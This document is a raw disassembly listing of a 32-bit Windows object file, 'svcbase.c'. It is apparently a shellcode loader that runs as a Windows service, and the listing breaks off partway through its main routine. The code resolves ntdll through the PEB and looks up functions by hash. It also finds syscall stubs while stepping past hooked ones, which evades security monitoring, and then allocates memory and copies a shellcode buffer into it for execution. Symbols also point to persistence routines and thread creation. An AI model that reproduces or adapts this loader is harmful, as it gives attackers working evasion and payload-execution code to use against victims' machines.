
26_svcbase_o_x86.bin:	file format coff-i386
architecture: i386
start address: 0x00000000
Characteristics 0x104
	line numbers stripped
	32 bit words

Time/Date               Thu Jan  1 08:00:00 1970

Sections:
Idx Name                        Size     VMA      Type
  0 .text                       00000000 00000000 TEXT
  1 .data                       00000010 00000000 DATA
  2 .bss                        00000000 00000000 BSS
  3 .text$ServiceCtrlHandler    00000020 00000000 TEXT
  4 .text$task_memcpy           00000028 00000000 TEXT
  5 .text$task_memset           00000024 00000000 TEXT
  6 .text$findNtdllViaLdr       0000002c 00000000 TEXT
  7 .text$updateHash            0000001c 00000000 TEXT
  8 .text$finalizeHash          00000020 00000000 TEXT
  9 .text$returnCharHash        00000030 00000000 TEXT
 10 .text$findFunctionPtr_basic 00000064 00000000 TEXT
 11 .text$pivotSyscallJumps     00000064 00000000 TEXT
 12 .text$getSyscallAddr        00000024 00000000 TEXT
 13 .text$SvcMain               0000040c 00000000 TEXT
 14 .text$SetPersistence        000000e8 00000000 TEXT
 15 .text$ServiceMain           0000017c 00000000 TEXT
 16 .text.startup.main          00000048 00000000 TEXT
 17 .data$css_ServiceStopEvent  00000004 00000000 DATA
 18 .drectve                    0000003c 00000000 DATA
 19 .rdata$zzz                  00000020 00000000 DATA

SYMBOL TABLE:
[ 0](sec -2)(fl 0x00)(ty   0)(scl  67) (nx 1) 0x00000000 .file
AUX svcbase.c
[ 2](sec  4)(fl 0x00)(ty  20)(scl   2) (nx 1) 0x00000000 _ServiceCtrlHandler@4
AUX Unknown
[ 4](sec  5)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _task_memcpy
[ 5](sec  6)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _task_memset
[ 6](sec  7)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _findNtdllViaLdr
[ 7](sec  8)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _updateHash
[ 8](sec  9)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _finalizeHash
[ 9](sec 10)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _returnCharHash
[10](sec 11)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _findFunctionPtr_basic
[11](sec 12)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _pivotSyscallJumps
[12](sec 13)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _getSyscallAddr
[13](sec 14)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _SvcMain
[14](sec 15)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _SetPersistence
[15](sec 16)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _ServiceMain@8
[16](sec 17)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _main
[17](sec  1)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[19](sec  2)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data
AUX scnlen 0x10 nreloc 2 nlnno 0 checksum 0x0 assoc 0 comdat 0
[21](sec  3)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .bss
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[23](sec  4)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$ServiceCtrlHandler
AUX scnlen 0x1d nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[25](sec  5)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memcpy
AUX scnlen 0x27 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[27](sec  6)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memset
AUX scnlen 0x22 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[29](sec  7)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findNtdllViaLdr
AUX scnlen 0x2b nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[31](sec  8)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$updateHash
AUX scnlen 0x1a nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[33](sec  9)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$finalizeHash
AUX scnlen 0x1d nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[35](sec 10)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$returnCharHash
AUX scnlen 0x2d nreloc 2 nlnno 0 checksum 0x0 assoc 0 comdat 0
[37](sec 11)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findFunctionPtr_basic
AUX scnlen 0x62 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[39](sec 12)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$pivotSyscallJumps
AUX scnlen 0x63 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[41](sec 13)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$getSyscallAddr
AUX scnlen 0x23 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[43](sec 14)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$SvcMain
AUX scnlen 0x40a nreloc 35 nlnno 0 checksum 0x0 assoc 0 comdat 0
[45](sec 15)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$SetPersistence
AUX scnlen 0xe5 nreloc 7 nlnno 0 checksum 0x0 assoc 0 comdat 0
[47](sec 16)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$ServiceMain
AUX scnlen 0x17a nreloc 34 nlnno 0 checksum 0x0 assoc 0 comdat 0
[49](sec 17)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text.startup.main
AUX scnlen 0x47 nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[51](sec 18)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data$css_ServiceStopEvent
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[53](sec 19)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .drectve
AUX scnlen 0x3b nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[55](sec 20)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$zzz
AUX scnlen 0x1e nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[57](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000004 _statusHandle
[58](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x0000001c _serviceStatus
[59](sec 18)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _css_ServiceStopEvent
[60](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__ExitProcess@4
[61](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SHELLCODE_SIZE
[62](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__GetNativeSystemInfo@4
[63](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SHELLCODE_BUFFER
[64](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _KEY_BUFFER
[65](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SERVICE_DESCR
[66](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__OpenSCManagerA@12
[67](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SERVICE_NAME
[68](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__OpenServiceA@12
[69](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__CloseServiceHandle@4
[70](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__ChangeServiceConfigA@44
[71](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__ChangeServiceConfig2A@12
[72](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__RegisterServiceCtrlHandlerA@8
[73](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__SetServiceStatus@8
[74](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__CreateEventA@16
[75](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__GetLastError@0
[76](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 ___main
[77](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__StartServiceCtrlDispatcherA@4
[78](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtAllocateVirtualMemory
[79](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtProtectVirtualMemory
[80](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtCreateThreadEx
[81](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtWaitForSingleObject

Disassembly of section .text$ServiceCtrlHandler:

00000000 <_ServiceCtrlHandler@4>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 83 ec 18                     	subl	$0x18, %esp
       6: 83 7d 08 01                  	cmpl	$0x1, 0x8(%ebp)
       a: 75 0d                        	jne	0x19 <_ServiceCtrlHandler@4+0x19>
       c: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
      13: ff 15 00 00 00 00            	calll	*0x0
			00000015:  IMAGE_REL_I386_DIR32	__imp__ExitProcess@4
      19: c9                           	leave
      1a: c2 04 00                     	retl	$0x4
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$task_memcpy:

00000000 <_task_memcpy>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 57                           	pushl	%edi
       4: 8b 45 08                     	movl	0x8(%ebp), %eax
       7: 56                           	pushl	%esi
       8: 8b 75 0c                     	movl	0xc(%ebp), %esi
       b: 85 c0                        	testl	%eax, %eax
       d: 74 12                        	je	0x21 <_task_memcpy+0x21>
       f: 85 f6                        	testl	%esi, %esi
      11: 74 0e                        	je	0x21 <_task_memcpy+0x21>
      13: 8b 55 10                     	movl	0x10(%ebp), %edx
      16: 89 c7                        	movl	%eax, %edi
      18: 01 c2                        	addl	%eax, %edx
      1a: 39 fa                        	cmpl	%edi, %edx
      1c: 74 05                        	je	0x23 <_task_memcpy+0x23>
      1e: a4                           	movsb	(%esi), %es:(%edi)
      1f: eb f9                        	jmp	0x1a <_task_memcpy+0x1a>
      21: 31 c0                        	xorl	%eax, %eax
      23: 5e                           	popl	%esi
      24: 5f                           	popl	%edi
      25: 5d                           	popl	%ebp
      26: c3                           	retl
      27: 90                           	nop

Disassembly of section .text$task_memset:

00000000 <_task_memset>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 53                           	pushl	%ebx
       4: 8b 45 08                     	movl	0x8(%ebp), %eax
       7: 85 c0                        	testl	%eax, %eax
       9: 74 14                        	je	0x1f <_task_memset+0x1f>
       b: 8b 4d 10                     	movl	0x10(%ebp), %ecx
       e: 89 c2                        	movl	%eax, %edx
      10: 01 c1                        	addl	%eax, %ecx
      12: 39 ca                        	cmpl	%ecx, %edx
      14: 74 09                        	je	0x1f <_task_memset+0x1f>
      16: 8a 5d 0c                     	movb	0xc(%ebp), %bl
      19: 42                           	incl	%edx
      1a: 88 5a ff                     	movb	%bl, -0x1(%edx)
      1d: eb f3                        	jmp	0x12 <_task_memset+0x12>
      1f: 5b                           	popl	%ebx
      20: 5d                           	popl	%ebp
      21: c3                           	retl
      22: 90                           	nop
      23: 90                           	nop

Disassembly of section .text$findNtdllViaLdr:

00000000 <_findNtdllViaLdr>:
       0: 64 a1 30 00 00 00            	movl	%fs:0x30, %eax
       6: 8b 40 0c                     	movl	0xc(%eax), %eax
       9: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%eax)         # imm = 0x5A4D
       e: 75 17                        	jne	0x27 <_findNtdllViaLdr+0x27>
      10: 8b 50 3c                     	movl	0x3c(%eax), %edx
      13: 8d 4a c0                     	leal	-0x40(%edx), %ecx
      16: 81 f9 bf 03 00 00            	cmpl	$0x3bf, %ecx            # imm = 0x3BF
      1c: 77 09                        	ja	0x27 <_findNtdllViaLdr+0x27>
      1e: 81 3c 10 50 45 00 00         	cmpl	$0x4550, (%eax,%edx)    # imm = 0x4550
      25: 74 03                        	je	0x2a <_findNtdllViaLdr+0x2a>
      27: 48                           	decl	%eax
      28: eb df                        	jmp	0x9 <_findNtdllViaLdr+0x9>
      2a: c3                           	retl
      2b: 90                           	nop

Disassembly of section .text$updateHash:

00000000 <_updateHash>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 0f be 45 0c                  	movsbl	0xc(%ebp), %eax
       7: 03 45 08                     	addl	0x8(%ebp), %eax
       a: 89 c2                        	movl	%eax, %edx
       c: c1 e8 08                     	shrl	$0x8, %eax
       f: 5d                           	popl	%ebp
      10: 01 d0                        	addl	%edx, %eax
      12: 89 c2                        	movl	%eax, %edx
      14: c1 e2 07                     	shll	$0x7, %edx
      17: 31 d0                        	xorl	%edx, %eax
      19: c3                           	retl
      1a: 90                           	nop
      1b: 90                           	nop

Disassembly of section .text$finalizeHash:

00000000 <_finalizeHash>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 8b 55 08                     	movl	0x8(%ebp), %edx
       6: 5d                           	popl	%ebp
       7: 89 d0                        	movl	%edx, %eax
       9: 83 f0 09                     	xorl	$0x9, %eax
       c: 01 c2                        	addl	%eax, %edx
       e: 89 d0                        	movl	%edx, %eax
      10: c1 e0 0d                     	shll	$0xd, %eax
      13: 31 d0                        	xorl	%edx, %eax
      15: 89 c2                        	movl	%eax, %edx
      17: c1 ea 13                     	shrl	$0x13, %edx
      1a: 01 d0                        	addl	%edx, %eax
      1c: c3                           	retl
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$returnCharHash:

00000000 <_returnCharHash>:
       0: 55                           	pushl	%ebp
       1: b8 10 00 00 00               	movl	$0x10, %eax
       6: 89 e5                        	movl	%esp, %ebp
       8: 83 ec 18                     	subl	$0x18, %esp
       b: 8b 4d 08                     	movl	0x8(%ebp), %ecx
       e: 0f be 11                     	movsbl	(%ecx), %edx
      11: 84 d2                        	testb	%dl, %dl
      13: 74 0f                        	je	0x24 <_returnCharHash+0x24>
      15: 89 54 24 04                  	movl	%edx, 0x4(%esp)
      19: 41                           	incl	%ecx
      1a: 89 04 24                     	movl	%eax, (%esp)
      1d: e8 00 00 00 00               	calll	0x22 <_returnCharHash+0x22>
			0000001e:  IMAGE_REL_I386_REL32	.text$updateHash
      22: eb ea                        	jmp	0xe <_returnCharHash+0xe>
      24: 89 45 08                     	movl	%eax, 0x8(%ebp)
      27: c9                           	leave
      28: e9 00 00 00 00               	jmp	0x2d <_returnCharHash+0x2d>
			00000029:  IMAGE_REL_I386_REL32	.text$finalizeHash
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$findFunctionPtr_basic:

00000000 <_findFunctionPtr_basic>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 57                           	pushl	%edi
       4: 56                           	pushl	%esi
       5: 53                           	pushl	%ebx
       6: 31 db                        	xorl	%ebx, %ebx
       8: 83 ec 2c                     	subl	$0x2c, %esp
       b: 8b 7d 0c                     	movl	0xc(%ebp), %edi
       e: 8b 47 3c                     	movl	0x3c(%edi), %eax
      11: 8b 74 07 78                  	movl	0x78(%edi,%eax), %esi
      15: 01 fe                        	addl	%edi, %esi
      17: 8b 46 20                     	movl	0x20(%esi), %eax
      1a: 01 f8                        	addl	%edi, %eax
      1c: 89 45 e4                     	movl	%eax, -0x1c(%ebp)
      1f: 8b 46 18                     	movl	0x18(%esi), %eax
      22: 89 45 e0                     	movl	%eax, -0x20(%ebp)
      25: 39 5d e0                     	cmpl	%ebx, -0x20(%ebp)
      28: 74 2e                        	je	0x58 <_findFunctionPtr_basic+0x58>
      2a: 8b 55 e4                     	movl	-0x1c(%ebp), %edx
      2d: 8b 04 9a                     	movl	(%edx,%ebx,4), %eax
      30: 01 f8                        	addl	%edi, %eax
      32: 89 04 24                     	movl	%eax, (%esp)
      35: e8 00 00 00 00               	calll	0x3a <_findFunctionPtr_basic+0x3a>
			00000036:  IMAGE_REL_I386_REL32	.text$returnCharHash
      3a: 3b 45 08                     	cmpl	0x8(%ebp), %eax
      3d: 75 16                        	jne	0x55 <_findFunctionPtr_basic+0x55>
      3f: 01 db                        	addl	%ebx, %ebx
      41: 01 fb                        	addl	%edi, %ebx
      43: 03 5e 24                     	addl	0x24(%esi), %ebx
      46: 0f b7 03                     	movzwl	(%ebx), %eax
      49: 8d 04 87                     	leal	(%edi,%eax,4), %eax
      4c: 03 46 1c                     	addl	0x1c(%esi), %eax
      4f: 03 38                        	addl	(%eax), %edi
      51: 89 f8                        	movl	%edi, %eax
      53: eb 05                        	jmp	0x5a <_findFunctionPtr_basic+0x5a>
      55: 43                           	incl	%ebx
      56: eb cd                        	jmp	0x25 <_findFunctionPtr_basic+0x25>
      58: 31 c0                        	xorl	%eax, %eax
      5a: 83 c4 2c                     	addl	$0x2c, %esp
      5d: 5b                           	popl	%ebx
      5e: 5e                           	popl	%esi
      5f: 5f                           	popl	%edi
      60: 5d                           	popl	%ebp
      61: c3                           	retl
      62: 90                           	nop
      63: 90                           	nop

Disassembly of section .text$pivotSyscallJumps:

00000000 <_pivotSyscallJumps>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 53                           	pushl	%ebx
       4: 8b 55 08                     	movl	0x8(%ebp), %edx
       7: 8b 4d 0c                     	movl	0xc(%ebp), %ecx
       a: 8b 45 10                     	movl	0x10(%ebp), %eax
       d: 80 7a ff cc                  	cmpb	$-0x34, -0x1(%edx)
      11: 74 4b                        	je	0x5e <_pivotSyscallJumps+0x5e>
      13: 85 c0                        	testl	%eax, %eax
      15: 75 03                        	jne	0x1a <_pivotSyscallJumps+0x1a>
      17: 83 ea 20                     	subl	$0x20, %edx
      1a: 80 7a 03 e9                  	cmpb	$-0x17, 0x3(%edx)
      1e: 8a 1a                        	movb	(%edx), %bl
      20: 74 05                        	je	0x27 <_pivotSyscallJumps+0x27>
      22: 80 fb e9                     	cmpb	$-0x17, %bl
      25: 75 05                        	jne	0x2c <_pivotSyscallJumps+0x2c>
      27: 41                           	incl	%ecx
      28: 31 c0                        	xorl	%eax, %eax
      2a: eb e1                        	jmp	0xd <_pivotSyscallJumps+0xd>
      2c: 31 c0                        	xorl	%eax, %eax
      2e: 80 fb b8                     	cmpb	$-0x48, %bl
      31: 75 2d                        	jne	0x60 <_pivotSyscallJumps+0x60>
      33: 80 7a 05 e8                  	cmpb	$-0x18, 0x5(%edx)
      37: 75 27                        	jne	0x60 <_pivotSyscallJumps+0x60>
      39: 80 7a 06 03                  	cmpb	$0x3, 0x6(%edx)
      3d: 75 21                        	jne	0x60 <_pivotSyscallJumps+0x60>
      3f: 80 7a 0d 8b                  	cmpb	$-0x75, 0xd(%edx)
      43: 75 1b                        	jne	0x60 <_pivotSyscallJumps+0x60>
      45: 80 7a 0e d4                  	cmpb	$-0x2c, 0xe(%edx)
      49: 75 15                        	jne	0x60 <_pivotSyscallJumps+0x60>
      4b: 0f b6 42 02                  	movzbl	0x2(%edx), %eax
      4f: c1 e0 08                     	shll	$0x8, %eax
      52: 89 c3                        	movl	%eax, %ebx
      54: 0f b6 42 01                  	movzbl	0x1(%edx), %eax
      58: 09 d8                        	orl	%ebx, %eax
      5a: 01 c8                        	addl	%ecx, %eax
      5c: eb 02                        	jmp	0x60 <_pivotSyscallJumps+0x60>
      5e: 31 c0                        	xorl	%eax, %eax
      60: 5b                           	popl	%ebx
      61: 5d                           	popl	%ebp
      62: c3                           	retl
      63: 90                           	nop

Disassembly of section .text$getSyscallAddr:

00000000 <_getSyscallAddr>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 8b 45 08                     	movl	0x8(%ebp), %eax
       6: 8d 50 14                     	leal	0x14(%eax), %edx
       9: 80 38 0f                     	cmpb	$0xf, (%eax)
       c: 75 0c                        	jne	0x1a <_getSyscallAddr+0x1a>
       e: 80 78 01 34                  	cmpb	$0x34, 0x1(%eax)
      12: 75 06                        	jne	0x1a <_getSyscallAddr+0x1a>
      14: 80 78 02 c3                  	cmpb	$-0x3d, 0x2(%eax)
      18: 74 07                        	je	0x21 <_getSyscallAddr+0x21>
      1a: 40                           	incl	%eax
      1b: 39 c2                        	cmpl	%eax, %edx
      1d: 75 ea                        	jne	0x9 <_getSyscallAddr+0x9>
      1f: 31 c0                        	xorl	%eax, %eax
      21: 5d                           	popl	%ebp
      22: c3                           	retl
      23: 90                           	nop

Disassembly of section .text$SvcMain:

00000000 <_SvcMain>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 57                           	pushl	%edi
       4: 56                           	pushl	%esi
       5: 53                           	pushl	%ebx
       6: 81 ec ac 00 00 00            	subl	$0xac, %esp
       c: e8 00 00 00 00               	calll	0x11 <_SvcMain+0x11>
			0000000d:  IMAGE_REL_I386_REL32	.text$findNtdllViaLdr
      11: 85 c0                        	testl	%eax, %eax
      13: 0f 84 e7 03 00 00            	je	0x400 <_SvcMain+0x400>
      19: 89 c6                        	movl	%eax, %esi
      1b: a1 00 00 00 00               	movl	0x0, %eax
			0000001c:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
      20: c7 04 24 10 39 1f ce         	movl	$0xce1f3910, (%esp)     # imm = 0xCE1F3910
      27: 8d 7d c4                     	leal	-0x3c(%ebp), %edi
      2a: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      2e: c7 45 b8 00 00 00 00         	movl	$0x0, -0x48(%ebp)
      35: 89 45 bc                     	movl	%eax, -0x44(%ebp)
      38: c7 45 c0 00 00 00 00         	movl	$0x0, -0x40(%ebp)
      3f: e8 00 00 00 00               	calll	0x44 <_SvcMain+0x44>
			00000040:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      44: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      48: c7 04 24 11 15 41 df         	movl	$0xdf411511, (%esp)     # imm = 0xDF411511
      4f: 89 45 a4                     	movl	%eax, -0x5c(%ebp)
      52: e8 00 00 00 00               	calll	0x57 <_SvcMain+0x57>
			00000053:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      57: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      5b: c7 04 24 15 03 47 6a         	movl	$0x6a470315, (%esp)     # imm = 0x6A470315
      62: 89 c3                        	movl	%eax, %ebx
      64: e8 00 00 00 00               	calll	0x69 <_SvcMain+0x69>
			00000065:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      69: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      6d: c7 04 24 58 3f 1c d9         	movl	$0xd91c3f58, (%esp)     # imm = 0xD91C3F58
      74: 89 45 a0                     	movl	%eax, -0x60(%ebp)
      77: e8 00 00 00 00               	calll	0x7c <_SvcMain+0x7c>
			00000078:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      7c: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      84: 89 45 9c                     	movl	%eax, -0x64(%ebp)
      87: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
      8a: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      92: 89 04 24                     	movl	%eax, (%esp)
      95: e8 00 00 00 00               	calll	0x9a <_SvcMain+0x9a>
			00000096:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      9a: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      a2: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      aa: 89 1c 24                     	movl	%ebx, (%esp)
      ad: 66 89 45 9a                  	movw	%ax, -0x66(%ebp)
      b1: e8 00 00 00 00               	calll	0xb6 <_SvcMain+0xb6>
			000000b2:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      b6: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      be: 66 89 45 98                  	movw	%ax, -0x68(%ebp)
      c2: 8b 45 a0                     	movl	-0x60(%ebp), %eax
      c5: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      cd: 89 04 24                     	movl	%eax, (%esp)
      d0: e8 00 00 00 00               	calll	0xd5 <_SvcMain+0xd5>
			000000d1:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      d5: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      dd: 66 89 45 96                  	movw	%ax, -0x6a(%ebp)
      e1: 8b 45 9c                     	movl	-0x64(%ebp), %eax
      e4: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      ec: 89 04 24                     	movl	%eax, (%esp)
      ef: e8 00 00 00 00               	calll	0xf4 <_SvcMain+0xf4>
			000000f0:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      f4: 66 89 45 94                  	movw	%ax, -0x6c(%ebp)
      f8: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
      fb: 89 04 24                     	movl	%eax, (%esp)
      fe: e8 00 00 00 00               	calll	0x103 <_SvcMain+0x103>
			000000ff:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     103: 89 1c 24                     	movl	%ebx, (%esp)
     106: 89 45 90                     	movl	%eax, -0x70(%ebp)
     109: e8 00 00 00 00               	calll	0x10e <_SvcMain+0x10e>
			0000010a:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     10e: 89 45 88                     	movl	%eax, -0x78(%ebp)
     111: 8b 45 a0                     	movl	-0x60(%ebp), %eax
     114: 89 04 24                     	movl	%eax, (%esp)
     117: e8 00 00 00 00               	calll	0x11c <_SvcMain+0x11c>
			00000118:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     11c: 89 45 8c                     	movl	%eax, -0x74(%ebp)
     11f: 8b 45 9c                     	movl	-0x64(%ebp), %eax
     122: 89 04 24                     	movl	%eax, (%esp)
     125: e8 00 00 00 00               	calll	0x12a <_SvcMain+0x12a>
			00000126:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     12a: b9 09 00 00 00               	movl	$0x9, %ecx
     12f: 89 c6                        	movl	%eax, %esi
     131: 31 c0                        	xorl	%eax, %eax
     133: f3 ab                        	rep		stosl	%eax, %es:(%edi)
     135: 8d 45 c4                     	leal	-0x3c(%ebp), %eax
     138: 89 04 24                     	movl	%eax, (%esp)
     13b: ff 15 00 00 00 00            	calll	*0x0
			0000013d:  IMAGE_REL_I386_DIR32	__imp__GetNativeSystemInfo@4
     141: 66 83 7d c4 09               	cmpw	$0x9, -0x3c(%ebp)
     146: 8b 55 88                     	movl	-0x78(%ebp), %edx
     149: 50                           	pushl	%eax
     14a: 0f 85 41 01 00 00            	jne	0x291 <_SvcMain+0x291>
     150: 8d 7d bc                     	leal	-0x44(%ebp), %edi
     153: 8d 75 b8                     	leal	-0x48(%ebp), %esi
     156: c7 44 24 14 04 00 00 00      	movl	$0x4, 0x14(%esp)
     15e: c7 44 24 10 00 30 00 00      	movl	$0x3000, 0x10(%esp)     # imm = 0x3000
     166: 89 7c 24 0c                  	movl	%edi, 0xc(%esp)
     16a: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     172: 89 74 24 04                  	movl	%esi, 0x4(%esp)
     176: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     17d: ff d3                        	calll	*%ebx
     17f: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     182: 83 ec 18                     	subl	$0x18, %esp
     185: 85 c0                        	testl	%eax, %eax
     187: 0f 84 73 02 00 00            	je	0x400 <_SvcMain+0x400>
     18d: 8b 15 00 00 00 00            	movl	0x0, %edx
			0000018f:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     193: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			00000197:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     19b: 89 04 24                     	movl	%eax, (%esp)
     19e: 89 54 24 08                  	movl	%edx, 0x8(%esp)
     1a2: e8 00 00 00 00               	calll	0x1a7 <_SvcMain+0x1a7>
			000001a3:  IMAGE_REL_I386_REL32	.text$task_memcpy
     1a7: a1 00 00 00 00               	movl	0x0, %eax
			000001a8:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     1ac: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     1b4: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
			000001b7:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     1bb: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     1bf: e8 00 00 00 00               	calll	0x1c4 <_SvcMain+0x1c4>
			000001c0:  IMAGE_REL_I386_REL32	.text$task_memset
     1c4: 31 c0                        	xorl	%eax, %eax
     1c6: 31 d2                        	xorl	%edx, %edx
